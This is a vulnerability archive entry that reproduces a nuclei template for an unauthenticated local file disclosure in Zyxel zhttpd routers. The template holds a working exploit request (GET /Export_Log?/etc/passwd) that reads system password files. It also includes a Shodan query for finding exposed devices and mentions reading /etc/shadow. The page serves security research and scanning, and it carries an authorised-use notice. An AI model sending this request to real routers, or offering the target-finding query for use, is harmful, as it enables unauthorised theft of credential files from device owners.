---
title: 'unauth-lfd-zhttpd: zhttpd - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: zhttpd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zyxel/unauth-lfd-zhttpd.yaml
biupoc_url: https://poc.biu.life/ti/BK_qK9SYUpIhCM_PeWEfEjXSbOs7sETbQNHFd9Vo05Su0GarvWFN5Xmi2056kM-ZfYQPYLT4dcfvBRT5tZ4rurhD8A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zyxel/unauth-lfd-zhttpd.yaml
- https://s4e.io/tools/zhttpd-local-file-inclusion
- https://www.youtube.com/watch?v=QLiskarZu3o
- https://github.com/projectdiscovery/nuclei-templates
- https://hackerone.com/reports/2778380
---

# unauth-lfd-zhttpd: zhttpd - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BK_qK9SYUpIhCM_PeWEfEjXSbOs7sETbQNHFd9Vo05Su0GarvWFN5Xmi2056kM-ZfYQPYLT4dcfvBRT5tZ4rurhD8A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zhttpd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

zhttpd is vulnerable to unauthenticated local inclusion including privileged files such as /etc/shadow. An attacker can read all files on the system by using this endpoint.

## PoC

```yaml
id: unauth-lfd-zhttpd

info:
  name: zhttpd - Local File Inclusion
  author: EvergreenCartoons
  severity: high
  description: |
    zhttpd is vulnerable to unauthenticated local inclusion including privileged files such as /etc/shadow. An attacker can read all files on the system by using this endpoint.
  reference:
    - https://sec-consult.com/blog/detail/enemy-within-unauthenticated-buffer-overflows-zyxel-routers/
    - https://sec-consult.com/vulnerability-lab/advisory/multiple-critical-vulnerabilities-in-multiple-zyxel-devices/
    - https://github.com/rapid7/metasploit-framework/pull/17388
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"VMG1312-B10D"
  tags: misconfig,unauth,zyxel,lfi,msf,vuln

http:
  - raw:
      - |
        GET /Export_Log?/etc/passwd HTTP/1.1
        Host: {{Hostname}}
        Accept: */*

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - 'application/octet-stream'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022030c7edc64dec56a6e5d5e0065086ff11bc344d4c1d90dfdd55168804595a5f8b022100a574469e9deb7c78d4b8b7169b81a0869a26f6ab8ea52ea8d96f7aed47760dd4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauth-lfd-zhttpd-zhttpd-local-file-inclusion.yaml`](../../pocs/2025/2025_unauth-lfd-zhttpd-zhttpd-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zyxel/unauth-lfd-zhttpd.yaml
- https://s4e.io/tools/zhttpd-local-file-inclusion
- https://www.youtube.com/watch?v=QLiskarZu3o
- https://github.com/projectdiscovery/nuclei-templates
- https://hackerone.com/reports/2778380
